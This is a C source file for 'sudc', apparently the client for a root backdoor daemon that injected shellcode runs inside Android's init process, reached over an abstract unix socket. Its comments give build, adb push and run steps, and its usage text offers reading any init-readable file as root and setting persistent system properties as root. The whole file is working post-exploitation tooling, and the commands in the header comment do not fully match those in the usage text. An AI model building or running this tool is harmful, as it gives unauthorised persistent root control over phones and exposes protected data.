/* sudc — su-daemon client (anomia r19).
 * Connects to the root service the r33 shellcode runs inside init (abstract namespace @anomia),
 * sends one command, prints the reply. Runs in the shell domain; the policy
 * grants shell->init unix_stream_socket connectto (measured from the phone's
 * own policy with setools).
 *
 * Commands (v1):
 *   I            identity reply from the daemon ("uid=0 (init) anomia-sud r19")
 *   M<name>      create /dev/<name> — root action proof, visible to `adb shell ls /dev`
 *
 * Build: clang --target=aarch64-linux-android29 -static -O2 sudc.c -o sudc
 * Push:  adb push sudc /data/local/tmp/ && adb shell chmod 755 /data/local/tmp/sudc
 * Run:   adb shell /data/local/tmp/sudc I
 */
#include <sys/socket.h>
#include <sys/un.h>
#include <stddef.h>
#include <unistd.h>
#include <stdio.h>
#include <string.h>

int main(int argc, char **argv) {
    if (argc < 2) {
        fprintf(stderr, "usage: sudc <cmd>\n  I              daemon identity\n  C<path>        READ ANY init-readable file as uid 0 (streams to stdout)\n  P<name>=<val>  set a property as root (persist.* SURVIVES reboot)\n");
        return 2;
    }
    int fd = socket(AF_UNIX, SOCK_STREAM, 0);
    if (fd < 0) { perror("socket"); return 1; }
    struct sockaddr_un a;
    memset(&a, 0, sizeof(a));
    a.sun_family = AF_UNIX;
    a.sun_path[0] = '\0';   /* abstract namespace: no node, no label checks */
    strcpy(a.sun_path + 1, "anomia");
    socklen_t alen = (socklen_t)(offsetof(struct sockaddr_un, sun_path) + 1 + strlen("anomia"));
    if (connect(fd, (struct sockaddr *)&a, alen) < 0) {
        perror("connect @anomia (abstract; is the daemon live? run the ritual)");
        return 1;
    }
    char buf[512];
    memset(buf, 0, sizeof(buf));
    if (argv[1][0] == 'P') {
        char *eq = strchr(argv[1] + 1, '=');
        if (!eq) { fprintf(stderr, "P needs name=value\n"); return 2; }
        *eq = 0;                       /* name\0value in one payload */
        int pl = (int)strlen(argv[1]) + (int)strlen(eq + 1);
        buf[0] = 'P';
        strcpy(buf + 1, argv[1] + 1);
        strcpy(buf + 2 + (int)strlen(argv[1] + 1), eq + 1);
        memset(buf + pl + 3, 0, sizeof(buf) - (size_t)pl - 3);
    } else {
        strncpy(buf, argv[1], 254);
    }
    if (write(fd, buf, 256) != 256) { perror("write"); return 1; }
    long total = 0;
    int n;
    if (argv[1][0] == 'P') {
        /* the property service's verdict: 4 raw bytes, 0 = accepted */
        n = (int)read(fd, buf, 4);
        if (n == 4 && memcmp(buf, "ERR\n", 4) == 0)
            printf("malformed request (daemon rejected the payload)\n");
        else if (n == 4) {
            unsigned v = (unsigned char)buf[0] | ((unsigned char)buf[1] << 8)
                       | ((unsigned char)buf[2] << 16) | ((unsigned char)buf[3] << 24);
            if (v == 0) printf("property set ACCEPTED (result 0)\n");
            else printf("failure code %u  (%s)\n", v,
                v == 13 ? "EACCES - the law blocked it"
              : v == 97 ? "EAFNOSUPPORT - wrong socket family (engine bug, report this)"
              : v == 111 ? "ECONNREFUSED - door not answering"
              : v == 91 ? "EPROTOTYPE - knock type mismatch"
              : v == 2 ? "ENOENT - path wrong"
              : "see errno tables");
        } else printf("(no verdict — connection closed early)\n");
    } else {
        while ((n = (int)read(fd, buf, sizeof(buf))) > 0) {
            fwrite(buf, 1, (size_t)n, stdout);
            total += n;
        }
        if (total == 0) printf("(no reply — daemon accepted but wrote nothing)\n");
        else if (isatty(1)) printf("\n");
    }
    close(fd);
    return 0;
}
